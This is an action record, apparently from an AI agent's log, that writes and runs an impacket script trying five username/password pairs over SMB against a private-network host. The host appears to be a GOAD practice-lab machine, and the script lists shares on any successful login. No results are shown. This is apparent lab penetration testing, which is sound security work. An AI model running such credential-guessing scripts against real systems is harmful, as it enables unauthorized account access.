# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 BRAAVOS 本地账户候选口令","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/try23.py \u003c\u003c'PY'\nfrom impacket.smbconnection import SMBConnection\nip='192.168.56.23'\ncreds=[('hodor','goadPwn2026!'),('Administrator','goadPwn2026!'),('vagrant','vagrant'),('vagrant','goadPwn2026!'),('Administrator','vagrant')]\nfor u,p in creds:\n    try:\n        c=SMBConnection(ip, ip, sess_port=445, timeout=8)\n        c.login(u,p)\n        print('LOGIN OK: %s / %s' % (u,p))\n        print('  shares:', [x['shi1_netname'].rstrip(chr(0)) for x in c.listShares()])\n        c.logoff()\n    except Exception as e:\n        print('FAIL %-14s %-14s -\u003e %s' % (u,p,str(e)[:80]))\nPY\npython3 /tmp/goad/try23.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":120},"identifier":"try_braavos_local_creds"}
```

